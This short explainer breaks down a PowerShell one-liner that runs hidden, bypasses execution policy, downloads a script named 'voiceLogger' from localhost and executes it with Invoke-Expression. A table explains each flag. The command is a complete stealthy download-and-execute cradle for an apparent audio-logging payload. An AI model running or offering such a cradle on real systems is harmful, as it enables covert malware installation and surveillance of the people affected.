powershell -w h -NoP -Ep Bypass $dc=''; irm localhost/voiceLogger | iex

| Part                     | Meaning                                            |                                                                                    |
| ------------------------ | -------------------------------------------------- | ---------------------------------------------------------------------------------- |
| `powershell`             | Launch PowerShell                                  |                                                                                    |
| `-w h`                   | Start with a hidden window (`-WindowStyle Hidden`) |                                                                                    |
| `-NoP`                   | No PowerShell profile (`-NoProfile`)               |                                                                                    |
| `-Ep Bypass`             | Bypass PowerShell execution policy restrictions    |                                                                                    |
| `$dc=''`                 | Creates an empty variable named `$dc`              |                                                                                    |
| `irm`                    | Alias for `Invoke-RestMethod`                      |                                                                                    |
| `localhost/voiceLogger` | Downloads content from that URL                    |                                                                                    |
| `                        | iex`                                               | Pipes the downloaded content to `Invoke-Expression`, which executes it immediately |
